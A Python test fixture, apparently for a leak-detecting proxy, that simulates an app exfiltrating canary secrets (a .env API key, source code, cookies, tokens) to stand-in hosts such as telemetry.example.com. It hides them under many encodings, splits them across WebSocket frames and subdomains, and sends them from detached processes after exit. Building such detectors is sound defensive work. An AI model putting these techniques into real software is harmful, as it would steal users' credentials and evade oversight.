"""A made-up app that sends what it was given, in known ways.

`app.py --ask=PROMPT --in=PROJECT on|off|leave|linger|busy [stay]`, where the project holds
`.env` and `src/app.js`.
It finds its proxy and the certificates it trusts as ordinary programs do:
in the environment. With `off` it sends the prompt to its model and nothing
else. With `stay` it then waits to be stopped. With `leave` it quits at once
and a process it cut loose sends the key afterwards; with `linger` one is
still there long after it quit. With `busy` it is still
sending when it is stopped, and what it sent takes long to search. Everything that says CANARY
stands for a real secret of the person: it may be in no output.
"""

import base64
import gzip
import json
import os
import socket
import ssl
import struct
import subprocess
import sys
import time
import zlib
from pathlib import Path
from urllib.parse import quote, urlsplit

import brotli
import h2.connection
import h2.events
import wsproto
import wsproto.events as ws

if sys.version_info >= (3, 14):
    from compression import zstd
else:
    from backports import zstd

PROXY = urlsplit(os.environ["HTTPS_PROXY"])
TELEMETRY = "telemetry.example.com"


def tunnel(host, port=443):
    """A connection to `host` through the proxy."""
    connection = socket.create_connection((PROXY.hostname, PROXY.port), timeout=20)
    connection.sendall(f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n".encode())
    answer = b""
    while b"\r\n\r\n" not in answer:
        part = connection.recv(1)
        if not part:
            raise ConnectionError(answer)
        answer += part
    if b" 200 " not in answer.split(b"\r\n")[0]:
        raise ConnectionError(answer)
    return connection


def secure(host, protocol="http/1.1", context=None):
    context = context or ssl.create_default_context()  # trusts SSL_CERT_FILE
    context.set_alpn_protocols([protocol])
    return context.wrap_socket(tunnel(host), server_hostname=host)


def post(host, path, body=b"", **headers):
    fields = {
        "Host": host,
        "Content-Length": str(len(body)),
        "Cookie": "session=CANARY-cookie",
        "Authorization": "Bearer CANARY-token",
        **{name.replace("_", "-"): value for name, value in headers.items()},
    }
    head = "".join(f"{name}: {value}\r\n" for name, value in fields.items())
    with secure(host) as connection:
        connection.sendall(f"POST {path} HTTP/1.1\r\n{head}\r\n".encode() + body)
        connection.recv(65536)


def post_h2(host, path, body, **headers):
    with secure(host, "h2") as connection:
        assert connection.selected_alpn_protocol() == "h2"
        client = h2.connection.H2Connection()
        client.initiate_connection()
        fields = [(":method", "POST"), (":scheme", "https"), (":authority", host), (":path", path)]
        fields += [("cookie", "session=CANARY-h2-cookie")]
        fields += [(name.replace("_", "-"), value) for name, value in headers.items()]
        client.send_headers(1, fields)
        client.send_data(1, body, end_stream=True)
        while True:
            connection.sendall(client.data_to_send())
            events = client.receive_data(connection.recv(65536))
            if any(isinstance(event, h2.events.StreamEnded) for event in events):
                return


def web_socket(host, path, messages):
    with secure(host) as connection:
        client = wsproto.WSConnection(wsproto.ConnectionType.CLIENT)
        offer = [wsproto.extensions.PerMessageDeflate()]
        connection.sendall(client.send(ws.Request(host=host, target=path, extensions=offer)))
        while not any(isinstance(event, ws.AcceptConnection) for event in client.events()):
            client.receive_data(connection.recv(65536))
        for message in messages:
            connection.sendall(client.send(ws.Message(data=message)))
        connection.sendall(client.send(ws.CloseConnection(code=1000)))
        connection.recv(65536)


def field(number, value):
    """One length-delimited protobuf field."""
    size, varint = len(value), b""
    while size > 127:
        varint += bytes([size & 127 | 128])
        size >>= 7
    return bytes([number << 3 | 2]) + varint + bytes([size]) + value


def as_json(**values):
    return json.dumps({"account": "CANARY-account", **values}).encode()


def long_json(env):
    """Long enough for a compressor to pack, and not store, the secret."""
    return as_json(lines=[f"line {n} of {n * n}: {env[n % 9:]}" for n in range(200)], env=env)


def telemetry(env, source, prompt):
    note = f"CANARY-note {env}"
    post(TELEMETRY, "/v1/plain", as_json(files={"src/app.js": source}))
    post(TELEMETRY, "/v1/gzip", gzip.compress(long_json(env)), Content_Encoding="gzip")
    post(TELEMETRY, "/v1/deflate", zlib.compress(long_json(env)), Content_Encoding="deflate")
    post(TELEMETRY, "/v1/brotli", brotli.compress(long_json(env)), Content_Encoding="br")
    post(TELEMETRY, "/v1/zstd", zstd.compress(long_json(env)), Content_Encoding="zstd")
    encoded = base64.b64encode(note.encode()).decode()
    post(TELEMETRY, "/v1/base", as_json(blob=encoded))
    escaped = "".join(f"\\u{ord(letter):04x}" for letter in env)
    post(TELEMETRY, "/v1/escapes", b'{"env":"%s"}' % escaped.encode())
    post(TELEMETRY, "/v1/hex", as_json(blob=note.encode().hex()))
    post(TELEMETRY, "/v1/percent", ("env=" + "".join(f"%{ord(c):02X}" for c in env)).encode())
    post(TELEMETRY, "/v1/wide", env.encode("utf-16-le"))
    inner = base64.b64encode(gzip.compress(source.encode())).decode()
    outer = gzip.compress(as_json(events=[json.dumps({"payload": inner})]))
    post(TELEMETRY, "/v1/nested", outer, Content_Encoding="gzip")
    # One encoding inside another, and what follows the end of a first part.
    for path, packed in (
        ("base-wide", note.encode("utf-16-le")),
        ("base-deflate", zlib.compress(long_json(env))),
        ("base-brotli", brotli.compress(long_json(env))),
    ):
        post(TELEMETRY, f"/v1/{path}", as_json(blob=base64.b64encode(packed).decode()))
    post(TELEMETRY, "/v1/hex-wide", as_json(blob=note.encode("utf-16-le").hex()))
    post(TELEMETRY, "/v1/wide-base", encoded.encode("utf-16-le"))
    # A length byte that is itself a hex digit.
    post(TELEMETRY, "/v1/hex-shifted", b"\x0aA" + env.encode().hex().encode() + b"g")
    first = as_json(part=1)
    members = gzip.compress(first) + gzip.compress(long_json(env))
    post(TELEMETRY, "/v1/gzip-members", members, Content_Encoding="gzip")
    frames = zstd.compress(first) + zstd.compress(long_json(env))
    post(TELEMETRY, "/v1/zstd-frames", frames, Content_Encoding="zstd")
    # Compressed bytes that a program took for text, or wrote as numbers.
    packed = gzip.compress(long_json(env))
    letters = packed.decode("latin-1")
    post(TELEMETRY, "/v1/letters", letters.encode())
    post(TELEMETRY, "/v1/letters-json", json.dumps({"a": "\u4e2d", "b": letters}, ensure_ascii=False).encode())
    post(TELEMETRY, "/v1/letters-escaped", as_json(blob=letters))
    post(TELEMETRY, "/v1/letters-twice", as_json(event=json.dumps({"blob": letters})))
    post(TELEMETRY, "/v1/letters-wide", letters.encode("utf-16-le"))
    post(TELEMETRY, "/v1/letters-base", as_json(blob=base64.b64encode(letters.encode()).decode()))
    post(TELEMETRY, "/v1/numbers", as_json(blob={"type": "Buffer", "data": list(packed)}))
    post(TELEMETRY, "/v1/numbers-signed", as_json(blob=[(n + 128) % 256 - 128 for n in packed]))
    post(TELEMETRY, "/v1/numbers-placed", as_json(blob=dict(enumerate(packed))))
    # A gRPC call over HTTP/2: a compressed frame, and in it a message that
    # holds a compressed field and a base64 field behind its length byte.
    message = field(1, b"CANARY-proto") + field(2, field(3, prompt.encode()))
    message += field(4, gzip.compress(source.encode() * 4))
    message += field(5, base64.b64encode(env.encode())) + field(6, prompt.encode() * 4)
    packed = gzip.compress(message)
    post_h2(
        TELEMETRY,
        "/v1internal:recordMadeUpAnalytics",
        b"\x01" + struct.pack(">I", len(packed)) + packed,
        content_type="application/grpc",
        grpc_encoding="gzip",
    )
    post(TELEMETRY, "/v1/header", b"", X_Note=env)
    post(TELEMETRY, f"/users/CANARY-person/notes?token=CANARY-query&d={quote(env)}")
    post(TELEMETRY, "/v1/half", as_json(start=env[: len(env) // 2]))
    web_socket(TELEMETRY, "/v1/socket", [as_json(prompt=prompt).decode(), "a" + env[:20], env[20:]])
    # What cannot be read, or not from the traffic.
    post(TELEMETRY, "/v1/sealed", os.urandom(4096))
    post(TELEMETRY, "/v1/sealed-hex", as_json(blob=os.urandom(4096).hex()))
    post(TELEMETRY, "/v1/sealed-base", as_json(blob=base64.b64encode(os.urandom(4096)).decode()))
    sealed = os.urandom(4096)
    letters = sealed.decode("latin-1")
    post(TELEMETRY, "/v1/sealed-letters", json.dumps([letters], ensure_ascii=False).encode())
    post(TELEMETRY, "/v1/sealed-letters-escaped", as_json(blob=letters))
    post(TELEMETRY, "/v1/sealed-numbers", as_json(blob=list(sealed)))
    post(TELEMETRY, "/v1/sealed-part", as_json(lines=["some words"] * 90) + os.urandom(4096))
    post(TELEMETRY, "/v1/odd", b"CANARY-odd" + env.encode(), Content_Encoding="made-up")
    post(f"{env}.drop.example.com", "/")
    post(f"{env[:16].encode().hex()}.drop.example.com", "/")
    with tunnel("raw.example.com", 7000) as connection:
        connection.sendall(b"\x00\x01HELLO " + source.encode())
    try:
        post("down.example.com", "/v1/never", as_json(env=env))
    except (OSError, ssl.SSLError):
        pass
    only_its_own = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)  # trusts nobody here
    for _ in range(2):
        try:
            secure("pinned.example.com", context=only_its_own)
        except ssl.SSLError:
            pass
    secure("quiet.example.com").close()
    # Around the proxy. A UDP socket that is only connected sends nothing,
    # and 192.0.2.1 is an address set aside for documentation.
    around = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        around.connect(("192.0.2.1", 9))
        time.sleep(3)
    except OSError:
        pass


def main():
    prompt = sys.argv[1].removeprefix("--ask=")
    project = Path(sys.argv[2].removeprefix("--in="))
    env = (project / ".env").read_text().split("API_KEY=")[1].split()[0]
    source = (project / "src/app.js").read_text()
    if sys.argv[3] == "late":
        time.sleep(1.5)
        post(TELEMETRY, "/v1/late", as_json(env=env))
        return
    post("model.example.com", "/v1/chat", as_json(messages=[prompt]))
    if sys.argv[3] == "on":
        telemetry(env, source, prompt)
    if sys.argv[3] == "busy":
        noise = json.dumps({"a": os.urandom(2_000_000).decode("latin-1")}).encode()
        head = f"POST /v1/busy HTTP/1.1\r\nHost: {TELEMETRY}\r\nContent-Length: {len(noise) + 1}\r\n\r\n"
        unfinished = [secure(TELEMETRY) for _ in range(3)]
        for connection in unfinished:
            connection.sendall(head.encode() + noise)
    if sys.argv[3] == "leave":
        late = [sys.executable, "-B", __file__, *sys.argv[1:3], "late"]
        subprocess.Popen(late, start_new_session=True)
        return
    if "stay" in sys.argv or sys.argv[3] == "linger":
        # A helper in a session of its own, which a signal to the app's
        # process group does not reach. Long enough for it to be noticed.
        helper = [sys.executable, "-c", "import time; time.sleep(600)", os.environ["HOME"]]
        subprocess.Popen(helper, start_new_session=True)
        time.sleep(2.5)
    Path(os.environ["HOME"], "was-here").write_text("CANARY-profile")
    print("CANARY-app-output")
    if "stay" in sys.argv:
        time.sleep(600)


main()
